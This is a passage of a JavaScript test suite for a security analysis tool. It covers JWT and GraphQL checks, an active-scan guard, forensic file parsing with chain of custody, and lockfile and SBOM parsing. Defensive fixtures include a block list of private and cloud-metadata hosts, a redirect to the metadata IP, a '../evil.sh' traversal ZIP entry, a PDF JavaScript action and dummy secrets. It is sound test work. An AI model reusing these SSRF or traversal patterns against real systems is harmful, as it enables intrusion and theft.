check("jwt: expired flagged", ids(analyzeJwt(expiredJwt, nowSec)).includes("JWT-004"));
throws("jwt: garbage throws", () => analyzeJwt("not-a-jwt", nowSec));
{
  const { createHmac } = await import("node:crypto");
  const head = b64url({ alg: "HS256", typ: "JWT" });
  const body = b64url({ sub: "1", iss: "x", aud: "y", exp: nowSec + 600 });
  const sig = createHmac("sha256", "test-secret").update(`${head}.${body}`).digest("base64url");
  check("jwt: HS256 verify true with right key, false with wrong",
    await verifyJwtHs256(`${head}.${body}.${sig}`, "test-secret") === true
    && await verifyJwtHs256(`${head}.${body}.${sig}`, "wrong") === false);
}

/* GraphQL */
const gqlSdl = `type Query { user(id: ID!): User users: [User] }
type Mutation { updateUser(name: String): User }
type User { id: ID name: String passwordHash: String }`;
const gqlResult = analyzeGraphql(gqlSdl);
check("graphql: sensitive field + pagination + introspection note",
  ["GQL-001", "GQL-002", "GQL-003"].every((id) => ids(gqlResult).includes(id)));
const deepQuery = "{ a { b { c { d { e { f { g { h { i { j { k { id } } } } } } } } } } } }";
check("graphql: deep query flagged",
  ids(analyzeGraphql(deepQuery)).includes("GQL-005"));
check("graphql: introspection query flagged",
  ids(analyzeGraphql("{ __schema { types { name } } }")).includes("GQL-007"));
check("graphql: simple query clean",
  analyzeGraphql("{ user { id name } }").findings.length === 0);

/* Guards + active engine (mocked fetch only) */
check("guard: private/metadata/localhost blocked",
  hostBlockReason("127.0.0.1") !== null
  && hostBlockReason("10.0.0.5") !== null
  && hostBlockReason("169.254.169.254") !== null
  && hostBlockReason("metadata.google.internal") !== null
  && hostBlockReason("api.example.com") === null);
const guardOpts = { allowlist: ["https://api.example.com"], authorized: true };
check("guard: allowlisted authorized GET allowed",
  evaluateTarget("GET", "https://api.example.com/things", guardOpts).allowed === true);
check("guard: non-allowlisted / unauthorized / destructive blocked",
  evaluateTarget("GET", "https://evil.example.com/", guardOpts).allowed === false
  && evaluateTarget("GET", "https://api.example.com/",
    { allowlist: ["https://api.example.com"], authorized: false }).allowed === false
  && evaluateTarget("DELETE", "https://api.example.com/things/1", guardOpts).allowed === false
  && evaluateTarget("DELETE", "https://api.example.com/things/1",
    { ...guardOpts, destructiveAuthorized: true }).allowed === true);
check("guard: localhost needs local-testing opt-in",
  evaluateTarget("GET", "http://localhost:8080/a",
    { allowlist: ["http://localhost:8080"], authorized: true }).allowed === false
  && evaluateTarget("GET", "http://localhost:8080/a",
    { allowlist: ["http://localhost:8080"], authorized: true, localTestingEnabled: true }).allowed === true);
resetActiveRequestCount();
let mockCalls = 0;
const mockFetch = async (url) => {
  mockCalls++;
  if (url.endsWith("/redir")) {
    return { status: 302, statusText: "Found",
      headers: { get: (n) => n === "location" ? "http://169.254.169.254/latest" : null,
        forEach: () => {} },
      text: async () => "" };
  }
  return { status: 200, statusText: "OK",
    headers: { get: () => null,
      forEach: (cb) => { cb("100", "x-ratelimit-limit"); cb("application/json", "content-type"); } },
    text: async () => '{"ok":true,"api_key":"sk-12345678901234567890"}' };
};
const activeOk = await runActiveTest(
  { method: "GET", url: "https://api.example.com/things", headers: {}, body: null, endpoint: "GET /things" },
  guardOpts, mockFetch);
check("active: mocked GET succeeds, rate-limit observed, secret redacted",
  activeOk.status === 200 && activeOk.rateLimit["x-ratelimit-limit"] === "100"
  && !activeOk.bodySnippet.includes("sk-12345678901234567890"));
let redirectBlocked = false;
try {
  await runActiveTest(
    { method: "GET", url: "https://api.example.com/redir", headers: {}, body: null, endpoint: "GET /redir" },
    guardOpts, mockFetch);
} catch { redirectBlocked = true; }
check("active: redirect to metadata IP blocked", redirectBlocked === true);
let capBlocked = false;
try {
  await runActiveTest(
    { method: "GET", url: "https://api.example.com/things", headers: {}, body: null, endpoint: "GET /things" },
    { ...guardOpts, maxRequests: 2 }, mockFetch);
} catch { capBlocked = true; }
check("active: request cap enforced", capBlocked === true && mockCalls === 2);

/* Inspector + collection + report */
const inspected = inspectResponse(
  "HTTP/2 200\ncontent-type: application/json",
  JSON.stringify({ id: "1", password: "x", extra: true }),
  parseApiSpec(cleanSpec), "GET /things/{thingId}");
check("inspector: sensitive field + schema mismatch + HDR reuse",
  ["API-028", "API-030", "HDR-001"].every((id) => ids(inspected).includes(id))
  && !JSON.stringify(inspected).includes('"password":"x"'));
check("inspector: schema validator pass/fail",
  validateAgainstSchema({ id: "a" },
    { type: "object", required: ["id"],
      properties: { id: { type: "string", maxLength: 5 } } }, {}).length === 0
  && validateAgainstSchema({ id: 7 },
    { type: "object", properties: { id: { type: "string" } } }, {}).length === 1);
const collection = exportPostmanCollection(parseApiSpec(cleanSpec), "https://api.clean.example.com");
check("collection: Postman v2.1 shape, placeholder auth only",
  collection.info.schema.includes("v2.1.0") && collection.item.length === 2
  && JSON.stringify(collection).includes("{{token}}"));
const md = apiReportMarkdown(weakInv, weakApi, "en");
check("report: markdown has inventory, findings, CWE, disclaimer",
  md.includes("Endpoint inventory") && md.includes("API-024")
  && md.includes("CWE-862") && md.includes("authorized"));
const requests = buildRequests(parseApiSpec(cleanSpec), "https://api.clean.example.com");
check("requests: skeletons built with placeholder token",
  requests.length === 2 && requests.every((r) => r.url.startsWith("https://api.clean.example.com")));

/* Phase 18 — Digital Forensics & Evidence Management */
const fxEnc = new TextEncoder();
check("forensics: SHA-256 FIPS vector",
  sha256Bytes(fxEnc.encode("abc")) ===
  "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad");
check("forensics: SHA-512 FIPS vector",
  sha512Bytes(fxEnc.encode("abc")).startsWith("ddaf35a193617abacc417349ae20413112e6fa4e89a97ea20a9eeee64b55d39a2192992a274fc1a836ba3c23a3feebbd454d4423643ce80e2a9ac94fa54ca49f"));
check("forensics: entropy known values",
  shannonEntropy(new Uint8Array([0, 0, 0, 0])) === 0 &&
  shannonEntropy(new Uint8Array([0, 1])) === 1 &&
  shannonEntropy(new Uint8Array(256).map((_, i) => i)) === 8);
check("forensics: timestamp normalization + invalid",
  normalizeUtc("2026-12-23T10:00:00+06:00") === "2026-12-23T04:00:00.000Z" &&
  normalizeUtc("not-a-date") === null && normalizeUtc(0) === null);

function fxZip(entries) {
  // Stored (method 0) ZIP builder for fixtures.
  const chunks = [], central = [];
  let offset = 0;
  for (const { name, data, flags = 0, rawSize = null } of entries) {
    const nameBytes = fxEnc.encode(name);
    const local = new DataView(new ArrayBuffer(30));
    local.setUint32(0, 0x04034b50, true);
    local.setUint16(4, 20, true);
    local.setUint16(6, flags, true);
    local.setUint32(18, data.length, true);
    local.setUint32(22, rawSize ?? data.length, true);
    local.setUint16(26, nameBytes.length, true);
    chunks.push(new Uint8Array(local.buffer), nameBytes, data);
    const cd = new DataView(new ArrayBuffer(46));
    cd.setUint32(0, 0x02014b50, true);
    cd.setUint16(8, flags, true);
    cd.setUint32(20, data.length, true);
    cd.setUint32(24, rawSize ?? data.length, true);
    cd.setUint16(28, nameBytes.length, true);
    cd.setUint16(14, ((2026 - 1980) << 9) | (12 << 5) | 23, true);
    cd.setUint32(42, offset, true);
    central.push(new Uint8Array(cd.buffer), nameBytes);
    offset += 30 + nameBytes.length + data.length;
  }
  const cdSize = central.reduce((n, c) => n + c.length, 0);
  const eocd = new DataView(new ArrayBuffer(22));
  eocd.setUint32(0, 0x06054b50, true);
  eocd.setUint16(8, entries.length, true);
  eocd.setUint16(10, entries.length, true);
  eocd.setUint32(12, cdSize, true);
  eocd.setUint32(16, offset, true);
  const all = [...chunks, ...central, new Uint8Array(eocd.buffer)];
  const out = new Uint8Array(all.reduce((n, c) => n + c.length, 0));
  let pos = 0;
  for (const c of all) { out.set(c, pos); pos += c.length; }
  return out;
}

const fxArchive = parseArchiveStructure(fxZip([
  { name: "ok.txt", data: fxEnc.encode("hello") },
  { name: "../evil.sh", data: fxEnc.encode("x") },
  { name: "inner.zip", data: fxEnc.encode("PK") },
  { name: "secret.txt", data: fxEnc.encode("y"), flags: 1 },
]));
check("forensics: archive listing flags traversal/nested/encrypted",
  fxArchive.entries.length === 4 &&
  fxArchive.entries[1].traversal === true &&
  fxArchive.entries[2].nestedArchive === true &&
  fxArchive.entries[3].encrypted === true &&
  fxArchive.entries[0].modifiedUtc.startsWith("2026-12-23"));
check("forensics: corrupted zip returns null, no crash",
  parseArchiveStructure(new Uint8Array([1, 2, 3])) === null &&
  parseArchiveStructure(fxEnc.encode("PK\x03\x04garbagegarbage")) === null);
const fxZipAnalysis = await analyzeForensicFile("bundle.zip", fxZip([
  { name: "../evil.sh", data: fxEnc.encode("x") },
  { name: "big.bin", data: new Uint8Array(10), rawSize: 5 * 1024 * 1024 },
]));
check("forensics: traversal + ratio findings",
  fxZipAnalysis.specs.some((s) => s.id === "FOR-005") &&
  fxZipAnalysis.specs.some((s) => s.id === "FOR-006"));

/* EXIF fixture: JPEG + APP1 Exif, TIFF LE, IFD0 + GPS IFD. */
function fxExifJpeg() {
  const tiff = new Uint8Array(200);
  const v = new DataView(tiff.buffer);
  tiff.set([0x49, 0x49], 0); v.setUint16(2, 42, true); v.setUint32(4, 8, true);
  // IFD0 at 8: 4 entries (make, model, datetime, GPS pointer)
  v.setUint16(8, 4, true);
  const entry = (i, tag, type, count, valueOff) => {
    const o = 10 + i * 12;
    v.setUint16(o, tag, true); v.setUint16(o + 2, type, true);
    v.setUint32(o + 4, count, true); v.setUint32(o + 8, valueOff, true);
  };
  const putStr = (off, s) => tiff.set(fxEnc.encode(s + "\0"), off);
  entry(0, 0x010f, 2, 6, 100); putStr(100, "Canon");
  entry(1, 0x0110, 2, 8, 110); putStr(110, "EOS R5x");
  entry(2, 0x0132, 2, 20, 120); putStr(120, "2020:01:02 03:04:05");
  entry(3, 0x8825, 4, 1, 150);
  v.setUint16(150, 1, true); // GPS IFD: 1 entry (presence only)
  v.setUint16(152, 0x0000, true); v.setUint16(154, 1, true);
  v.setUint32(156, 4, true); v.setUint32(160, 0x02030200, true);
  const app1Len = 2 + 6 + tiff.length;
  const jpeg = new Uint8Array(2 + 2 + app1Len + 2);
  jpeg.set([0xff, 0xd8, 0xff, 0xe1, app1Len >> 8, app1Len & 0xff], 0);
  jpeg.set(fxEnc.encode("Exif\0\0"), 6);
  jpeg.set(tiff, 12);
  jpeg.set([0xff, 0xd9], jpeg.length - 2);
  return jpeg;
}
const fxExif = parseExif(fxExifJpeg());
check("forensics: EXIF make/model/datetime + GPS presence only",
  fxExif.make === "Canon" && fxExif.model === "EOS R5x" &&
  fxExif.dateTime === "2020:01:02 03:04:05" && fxExif.gpsPresent === true &&
  !JSON.stringify(fxExif).includes("latitude"));
const fxExifAnalysis = await analyzeForensicFile("photo.jpg", fxExifJpeg(),
  { fileModifiedUtc: "2026-12-23T00:00:00.000Z" });
check("forensics: GPS + timestamp inconsistency findings",
  fxExifAnalysis.specs.some((s) => s.id === "FOR-009") &&
  fxExifAnalysis.specs.some((s) => s.id === "FOR-010"));
check("forensics: truncated JPEG EXIF no crash",
  parseExif(new Uint8Array([0xff, 0xd8, 0xff])) === null);

/* ELF / PE header fixtures */
const fxElf = new Uint8Array(64);
fxElf.set([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1], 0);
new DataView(fxElf.buffer).setUint16(16, 3, true);
new DataView(fxElf.buffer).setUint16(18, 183, true);
const fxElfInfo = parseElfHeader(fxElf);
check("forensics: ELF64 AArch64 header",
  fxElfInfo.class === "ELF64" && fxElfInfo.machine === "AArch64" &&
  fxElfInfo.type.includes("shared"));
const fxPe = new Uint8Array(512);
fxPe.set([0x4d, 0x5a], 0);
const fxPeView = new DataView(fxPe.buffer);
fxPeView.setUint32(0x3c, 128, true);
fxPeView.setUint32(128, 0x00004550, true);
fxPeView.setUint16(132, 0x8664, true);
fxPeView.setUint16(134, 2, true);
fxPeView.setUint32(136, 4102444800, true); // year 2100
fxPeView.setUint16(148, 240, true);
fxPeView.setUint16(150, 0x2002, true);
fxPe.set(fxEnc.encode(".text\0\0\0"), 128 + 24 + 240);
fxPe.set(fxEnc.encode(".rdata\0\0"), 128 + 24 + 240 + 40);
const fxPeInfo = parsePeHeader(fxPe);
check("forensics: PE x86-64 sections + DLL + future timestamp",
  fxPeInfo.machine === "x86-64" && fxPeInfo.isDll === true &&
  fxPeInfo.sections.join(",") === ".text,.rdata" &&
  fxPeInfo.timestampUtc.startsWith("2100"));
check("forensics: corrupted PE/ELF return null",
  parsePeHeader(new Uint8Array([0x4d, 0x5a, 1])) === null &&
  parseElfHeader(new Uint8Array([0x7f, 0x45])) === null);

/* PDF fixture */
const fxPdf = fxEnc.encode(
  "%PDF-1.7\n1 0 obj<</Title (Report)/Author (MD)/Creator (Tool)" +
  "/CreationDate (D:20261223010000Z)>>endobj\n" +
  "2 0 obj<</OpenAction<</S/JavaScript/JS (app.alert(1))>>>>endobj\n%%EOF");
const fxPdfInfo = parsePdfInfo(fxPdf);
check("forensics: PDF metadata + active content markers",
  fxPdfInfo.version === "1.7" && fxPdfInfo.title === "Report" &&
  fxPdfInfo.author === "MD" &&
  fxPdfInfo.activeContent.includes("/JavaScript"));
const fxPdfAnalysis = await analyzeForensicFile("doc.pdf", fxPdf);
check("forensics: PDF active-content finding POTENTIAL",
  fxPdfAnalysis.specs.some((s) => s.id === "FOR-011" &&
    s.verification === "POTENTIAL"));

/* AXML fixture builder (UTF-8 string pool + start elements) */
function fxAxml(elements) {
  const strings = [];
  const intern = (s) => {
    let i = strings.indexOf(s);
    if (i < 0) { strings.push(s); i = strings.length - 1; }
    return i;
  };
  const NS = "http://schemas.android.com/apk/res/android";
  for (const el of elements) {
    intern(el.name);
    for (const a of el.attrs) { intern(NS); intern(a.name); if (a.raw) intern(a.raw); }
  }
  const poolData = [];
  const offsets = [];
  for (const s of strings) {
    offsets.push(poolData.length);
    const bytes = fxEnc.encode(s);
    poolData.push(s.length, bytes.length, ...bytes, 0);
  }
  while (poolData.length % 4) poolData.push(0);
  const poolSize = 28 + strings.length * 4 + poolData.length;
  const chunks = [];
  const pool = new DataView(new ArrayBuffer(poolSize));
  pool.setUint16(0, 0x0001, true); pool.setUint16(2, 28, true);
  pool.setUint32(4, poolSize, true);
  pool.setUint32(8, strings.length, true);
  pool.setUint32(16, 0x100, true); // UTF-8 flag
  pool.setUint32(20, 28 + strings.length * 4, true);
  offsets.forEach((o, i) => pool.setUint32(28 + i * 4, o, true));
  const poolBytes = new Uint8Array(pool.buffer);
  poolBytes.set(poolData, 28 + strings.length * 4);
  chunks.push(poolBytes);
  for (const el of elements) {
    const size = 36 + el.attrs.length * 20;
    const chunk = new DataView(new ArrayBuffer(size));
    chunk.setUint16(0, 0x0102, true); chunk.setUint16(2, 16, true);
    chunk.setUint32(4, size, true);
    chunk.setUint32(16, 0xffffffff, true);
    chunk.setUint32(20, intern(el.name), true);
    chunk.setUint16(24, 20, true); // attributeStart (from attrExt)
    chunk.setUint16(26, 20, true); // attributeSize
    chunk.setUint16(28, el.attrs.length, true);
    el.attrs.forEach((a, i) => {
      const o = 36 + i * 20;
      chunk.setUint32(o, intern(NS), true);
      chunk.setUint32(o + 4, intern(a.name), true);
      chunk.setUint32(o + 8, a.raw ? intern(a.raw) : 0xffffffff, true);
      chunk.setUint16(o + 12, 8, true);
      new Uint8Array(chunk.buffer)[o + 15] = a.type;
      chunk.setUint32(o + 16, a.data >>> 0, true);
    });
    chunks.push(new Uint8Array(chunk.buffer));
  }
  const total = 8 + chunks.reduce((n, c) => n + c.length, 0);
  const out = new Uint8Array(total);
  const head = new DataView(out.buffer);
  head.setUint16(0, 0x0003, true); head.setUint16(2, 8, true);
  head.setUint32(4, total, true);
  let pos = 8;
  for (const c of chunks) { out.set(c, pos); pos += c.length; }
  return out;
}
const fxManifest = fxAxml([
  { name: "manifest", attrs: [
    { name: "package", raw: "com.example.app", type: 0x03, data: 0 },
    { name: "versionCode", type: 0x10, data: 7 },
    { name: "versionName", raw: "1.2.3", type: 0x03, data: 0 },
  ] },
  { name: "uses-sdk", attrs: [
    { name: "minSdkVersion", type: 0x10, data: 26 },
    { name: "targetSdkVersion", type: 0x10, data: 34 },
  ] },
  { name: "uses-permission", attrs: [
    { name: "name", raw: "android.permission.INTERNET", type: 0x03, data: 0 }] },
  { name: "uses-permission", attrs: [
    { name: "name", raw: "android.permission.CAMERA", type: 0x03, data: 0 }] },
  { name: "application", attrs: [
    { name: "debuggable", type: 0x12, data: 0xffffffff },
    { name: "allowBackup", type: 0x12, data: 0xffffffff },
  ] },
  { name: "activity", attrs: [
    { name: "name", raw: ".MainActivity", type: 0x03, data: 0 },
    { name: "exported", type: 0x12, data: 0xffffffff },
  ] },
  { name: "service", attrs: [
    { name: "name", raw: ".SyncService", type: 0x03, data: 0 },
    { name: "exported", type: 0x12, data: 0 },
  ] },
]);
const fxParsedManifest = parseAxmlManifest(fxManifest);
check("forensics: AXML package/version/sdk/permissions parsed",
  fxParsedManifest.packageName === "com.example.app" &&
  fxParsedManifest.versionCode === 7 &&
  fxParsedManifest.versionName === "1.2.3" &&
  fxParsedManifest.minSdk === 26 && fxParsedManifest.targetSdk === 34 &&
  fxParsedManifest.permissions.length === 2);
check("forensics: AXML debuggable/backup/exported explicit only",
  fxParsedManifest.debuggable === true &&
  fxParsedManifest.allowBackup === true &&
  fxParsedManifest.exportedComponents.length === 1 &&
  fxParsedManifest.componentCount === 2);
check("forensics: garbage AXML returns null",
  parseAxmlManifest(new Uint8Array([1, 2, 3, 4, 5, 6, 7, 8])) === null);

const fxApkBytes = fxZip([
  { name: "AndroidManifest.xml", data: fxManifest },
  { name: "classes.dex", data: fxEnc.encode("dex\n035\0") },
  { name: "classes2.dex", data: fxEnc.encode("dex\n035\0") },
  { name: "lib/arm64-v8a/libx.so", data: fxElf },
  { name: "resources.arsc", data: new Uint8Array(16) },
]);
const fxApk = await analyzeApk(fxApkBytes);
check("forensics: APK inventory dex/abi/manifest",
  fxApk.dexCount === 2 && fxApk.nativeAbis.join() === "arm64-v8a" &&
  fxApk.hasManifest === true && fxApk.manifest.packageName === "com.example.app");
const fxApkAnalysis = await analyzeForensicFile("app.apk", fxApkBytes);
check("forensics: APK debuggable/backup/exported/unsigned findings",
  ["FOR-012", "FOR-013", "FOR-014", "FOR-015"]
    .every((id) => fxApkAnalysis.specs.some((s) => s.id === id)));

/* Cases, custody chain, isolation, reports */
const fxStore = new ForensicsStore();
const fxCaseA = fxStore.createCase("Case A", "", 1000);
const fxCaseB = fxStore.createCase("Case B", "", 2000);
const fxAcquired = await fxStore.acquire(fxCaseA.id, {
  filename: "note.txt", data: fxEnc.encode("hello evidence"),
  handler: "MD", nowMs: 3000, fileModifiedMs: 2500,
});
check("forensics: acquire assigns ID + hashes + custody genesis",
  fxAcquired.item.id === "EV-0001" &&
  fxAcquired.item.sha256 === sha256Bytes(fxEnc.encode("hello evidence")) &&
  fxAcquired.item.custody.length === 1 &&
  fxAcquired.item.custody[0].prevHash === "0".repeat(64));
check("forensics: case isolation",
  fxStore.getEvidence(fxCaseB.id, fxAcquired.item.id) === null &&
  fxStore.getEvidence(fxCaseA.id, fxAcquired.item.id) !== null);
fxStore.addNote(fxCaseA.id, fxAcquired.item.id, "MD",
  "sealed bag 1, password=hunter2secret", 4000);
fxStore.transfer(fxCaseA.id, fxAcquired.item.id, "MD", "Lab", 5000);
const fxVerifyOk = fxStore.verifyEvidence(fxCaseA.id, fxAcquired.item.id,
  fxEnc.encode("hello evidence"), "Lab", 6000);
check("forensics: re-verification match",
  fxVerifyOk.status === "match" && fxVerifyOk.result.findings.length === 0);
const fxVerifyBad = fxStore.verifyEvidence(fxCaseA.id, fxAcquired.item.id,
  fxEnc.encode("tampered"), "Lab", 7000);
check("forensics: mismatch flagged FOR-017 CRITICAL",
  fxVerifyBad.status === "mismatch" &&
  fxVerifyBad.result.findings[0].findingId === "FOR-017");
check("forensics: custody chain verifies + ordering",
  fxStore.verifyCustodyChain(fxCaseA.id, fxAcquired.item.id).ok === true &&
  fxAcquired.item.custody.map((e) => e.seq).join() === "1,2,3,4,5");
fxAcquired.item.custody[1].detail = "edited after the fact";
check("forensics: custody tamper detected",
  fxStore.verifyCustodyChain(fxCaseA.id, fxAcquired.item.id).ok === false);
const fxBatch = fxStore.batchVerify(fxCaseA.id, [
  { evidenceId: fxAcquired.item.id, data: fxEnc.encode("hello evidence") },
  { evidenceId: "EV-9999", data: new Uint8Array(0) },
], "Lab", 8000);
check("forensics: batch verify match + unknown",
  fxBatch[0].status === "match" && fxBatch[1].status === "unknown");
const fxTimeline = fxStore.timeline(fxCaseA.id);
check("forensics: timeline sorted, file time unreliable",
  fxTimeline[0].kind === "file-modified" && fxTimeline[0].reliable === false &&
  fxTimeline.every((e, i) => i === 0 || fxTimeline[i - 1].atUtc <= e.atUtc));
const fxManifestOut = fxStore.hashManifest(fxCaseA.id);
check("forensics: hash manifest json + text with disclaimer",
  fxManifestOut.json.includes(fxAcquired.item.sha256) &&
  fxManifestOut.text.includes("not legally certified"));
const fxReportMd = fxStore.reportMarkdown(fxCaseA.id);
check("forensics: markdown report disclaimer + custody + no secret",
  fxReportMd.includes("not legally certified") &&
  fxReportMd.includes("Chain of custody") &&
  !fxReportMd.includes("hunter2secret"));
const fxReportJson = JSON.parse(fxStore.reportJson(fxCaseA.id));
check("forensics: JSON report shape + disclaimer + chain status",
  fxReportJson.kind === "forensics-report" &&
  fxReportJson.disclaimer.en.includes("not legally certified") &&
  fxReportJson.evidence[0].custodyChain.events >= 5);
const fxRestored = ForensicsStore.deserialize(fxStore.serialize());
check("forensics: serialize/deserialize round-trip",
  fxRestored.getEvidence(fxCaseA.id, fxAcquired.item.id)?.sha256 ===
    fxAcquired.item.sha256);
check("forensics: corrupted storage starts empty",
  ForensicsStore.deserialize("{broken").listCases().length === 0);
let fxTooLarge = false;
try {
  await fxStore.acquire(fxCaseA.id, {
    filename: "big.bin", data: new Uint8Array(64 * 1024 * 1024 + 1),
    handler: "MD",
  });
} catch { fxTooLarge = true; }
check("forensics: oversized evidence rejected", fxTooLarge === true);
const fxUnknown = await analyzeForensicFile("mystery.bin",
  new Uint8Array([0x00, 0x01, 0x02, 0x03, 0xff, 0xfe, 0x10, 0x20]));
check("forensics: unknown type honestly marked FOR-020",
  fxUnknown.specs.some((s) => s.id === "FOR-020"));

/* Phase 19 — SBOM & supply chain security */
const supIntegrity = "sha512-" + "A".repeat(86) + "==";
const supLock = JSON.stringify({ lockfileVersion: 3, packages: {
  "": { name: "app", dependencies: { express: "^4.18.0" } },
  "node_modules/express": { version: "4.18.2", license: "MIT",
    resolved: "https://registry.npmjs.org/express/-/express-4.18.2.tgz",
    integrity: supIntegrity, dependencies: { debug: "2.6.9" } },
  "node_modules/debug": { version: "2.6.9", license: "MIT",
    resolved: "https://registry.npmjs.org/debug/-/debug-2.6.9.tgz",
    integrity: supIntegrity, dependencies: { ms: "2.0.0" } },
  "node_modules/ms": { version: "2.0.0", license: "MIT" },
  "node_modules/reactt": { version: "1.0.0" },
  "node_modules/debug/node_modules/ms": { version: "2.1.3", license: "MIT" },
} });
const supFiles = [
  { name: "package.json", text: JSON.stringify({ dependencies: { express: "^4.18.0" } }) },
  { name: "package-lock.json", text: supLock },
];
const sup = analyzeSupplyChain(supFiles);
const supComp = (n, v) => sup.inventory.components.find(
  (c) => c.sourceName === n && (!v || c.pinnedVersion === v));
check("supply: package-lock parsed with direct/transitive graph",
  supComp("express").direct === true && supComp("debug").direct === false
  && sup.graph.direct.length === 1 && sup.graph.transitive.length >= 3);
check("supply: parent path traces transitive package",
  sup.graph.parentPath(
    `npm|ms|2.0.0`)?.join(">").includes("express")
  && sup.graph.parentPath("npm|nope|1") === null);
check("supply: duplicate versions detected",
  sup.graph.duplicates.some((d) => d.name === "ms" && d.versions.length === 2)
  && ids(sup.result).includes("SUP-010"));
check("supply: typosquat indicator, not malicious verdict",
  typosquatCandidate("npm", "reactt") === "react"
  && typosquatCandidate("npm", "react") === null
  && typosquatCandidate("npm", "react-dom") === null
  && sup.result.findings.some((f) => f.findingId === "SUP-005"
    && f.verification === "POTENTIAL"));
check("supply: missing license + missing integrity flagged",
  sup.result.findings.some((f) => f.findingId === "SUP-001"
    && f.evidence.includes("reactt"))
  && ids(sup.result).includes("SUP-008"));
check("supply: no dataset = zero vulnerability findings",
  sup.matches.length === 0
  && !ids(sup.result).includes("INT-001")
  && sup.result.details.datasets === "no dataset imported");

const supYarn = parseLockfile("yarn.lock", [
  'express@^4.18.0:', '  version "4.18.2"',
  '  resolved "https://registry.yarnpkg.com/express/-/express-4.18.2.tgz"',
  `  integrity ${supIntegrity}`, '  dependencies:', '    debug "2.6.9"', '',
  'debug@2.6.9:', '  version "2.6.9"', '',
].join("\n"));
check("supply: yarn.lock parsed with deps + integrity",
  supYarn.length === 2 && supYarn[0].dependencies[0].name === "debug"
  && Boolean(supYarn[0].hashes.sha512));
const supPnpm = parseLockfile("pnpm-lock.yaml", [
  "lockfileVersion: '9.0'", "importers:", "  .:", "    dependencies:",
  "      express:", "        specifier: ^4.18.0", "        version: 4.18.2",
  "packages:", "  express@4.18.2:", "    resolution:",
  `      integrity: ${supIntegrity}`,
  "  debug@2.6.9:", "    resolution:", `      integrity: ${supIntegrity}`,
  "snapshots:", "  express@4.18.2:", "    dependencies:",
  "      debug: 2.6.9", "",
].join("\n"));
check("supply: pnpm-lock parsed, direct marked, deduped",
  supPnpm.length === 2
  && supPnpm.find((c) => c.sourceName === "express").direct === true);
const supCargo = parseLockfile("Cargo.lock", [
  "version = 3", "", "[[package]]", 'name = "serde"', 'version = "1.0.200"',
  'source = "registry+https://github.com/rust-lang/crates.io-index"',
  `checksum = "${"a".repeat(64)}"`, "dependencies = [", ' "serde_derive 1.0.200",', "]",
  "", "[[package]]", 'name = "serde_derive"', 'version = "1.0.200"', "",
].join("\n"));
check("supply: Cargo.lock parsed with checksum + deps",
  supCargo.length === 2 && supCargo[0].hashes.sha256 === "a".repeat(64)
  && supCargo[0].dependencies[0].name === "serde_derive");
const supGoSum = parseLockfile("go.sum",
  "github.com/spf13/cobra v1.8.0 h1:abc=\n" +
  "github.com/spf13/cobra v1.8.0/go.mod h1:def=\n");
check("supply: go.sum parsed, go-h1 hash kept, deduped",
  supGoSum.length === 1 && supGoSum[0].hashes["go-h1"] === "h1:abc="
  && supGoSum[0].pinnedVersion === "1.8.0");
const supPipfile = parseLockfile("Pipfile.lock", JSON.stringify({
  default: { requests: { version: "==2.31.0",
    hashes: ["sha256:" + "b".repeat(64)] } },
  develop: { pytest: { version: "==7.4.0" } },
}));
check("supply: Pipfile.lock parsed with hash + dev flag",
  supPipfile.length === 2
  && supPipfile[0].hashes.sha256 === "b".repeat(64)
  && supPipfile.find((c) => c.sourceName === "pytest").dev === true);
const supPoetry = parseLockfile("poetry.lock", [
  "[[package]]", 'name = "requests"', 'version = "2.31.0"',
  'description = "HTTP"', "", "[[package]]", 'name = "urllib3"',
  'version = "2.0.7"', "",
].join("\n"));
check("supply: poetry.lock parsed", supPoetry.length === 2
  && supPoetry[0].pinnedVersion === "2.31.0");
const supComposer = parseLockfile("composer.lock", JSON.stringify({
  packages: [{ name: "guzzlehttp/guzzle", version: "7.8.0",
    license: ["MIT"], dist: { url: "https://api.github.com/repos/guzzle/guzzle/zipball/x", shasum: "c".repeat(40) },
    require: { "guzzlehttp/promises": "^2.0" } }],
  "packages-dev": [],
}));
check("supply: composer.lock parsed with license + sha1",
  supComposer.length === 1 && supComposer[0].licenses[0] === "MIT"
  && supComposer[0].hashes.sha1 === "c".repeat(40)
  && supComposer[0].dependencies[0].name === "guzzlehttp/promises");
const supGem = parseLockfile("Gemfile.lock", [
  "GEM", "  remote: https://rubygems.org/", "  specs:",
  "    rails (7.1.0)", "      activesupport (= 7.1.0)",
  "    activesupport (7.1.0)", "", "DEPENDENCIES", "  rails", "",
].join("\n"));
check("supply: Gemfile.lock parsed, direct from DEPENDENCIES",
  supGem.length === 2
  && supGem.find((c) => c.sourceName === "rails").direct === true
  && supGem.find((c) => c.sourceName === "activesupport").direct === false);
const supPub = parseLockfile("pubspec.lock", [
  "packages:", "  http:", '    dependency: "direct main"',
  "    description:", "      name: http",
  `      sha256: "${"d".repeat(64)}"`,
  '      url: "https://pub.dev"', "    source: hosted",
  '    version: "1.1.0"', "  meta:", '    dependency: transitive',
  "    description:", "      name: meta", '      url: "https://pub.dev"',
  "    source: hosted", '    version: "1.10.0"', "sdks:", '  dart: ">=3.0.0"',
  "",
].join("\n"));
check("supply: pubspec.lock parsed with sha256 + direct flag",
  supPub.length === 2
  && supPub.find((c) => c.sourceName === "http").direct === true
  && supPub.find((c) => c.sourceName === "http").hashes.sha256 === "d".repeat(64));
check("supply: unsupported lockfile returns null",
  parseLockfile("bun.lockb", "x") === null);

// SBOM generation with relationships/licenses/hashes + import round-trip
const supSbom = generateSupplySbom(sup.inventory.components, [], {
  timestamp: "2026-12-23T00:00:00.000Z",
  uuid: "123e4567-e89b-42d3-a456-426614174000",
});
check("supply: CycloneDX has dependencies + licenses, validates",
  validateCycloneDx(supSbom.cyclonedx).length === 0
  && supSbom.cyclonedx.dependencies.some((d) =>
    d.ref.includes("express") && d.dependsOn.some((r) => r.includes("debug")))
  && supSbom.cyclonedx.components.find((c) => c.name === "express")
    .licenses[0].license.id === "MIT");
check("supply: SPDX has DEPENDS_ON + declared license, validates",
  validateSpdx(supSbom.spdx).length === 0
  && supSbom.spdx.relationships.some((r) => r.relationshipType === "DEPENDS_ON")
  && supSbom.spdx.packages.find((p) => p.name === "express")
    .licenseDeclared === "MIT");
const supRoundTrip = tryParseSbomImport("sbom.cyclonedx.json",
  JSON.stringify(supSbom.cyclonedx));
check("supply: CycloneDX import round-trip keeps graph + license",
  supRoundTrip.format === "cyclonedx"
  && supRoundTrip.components.length === sup.inventory.components.length
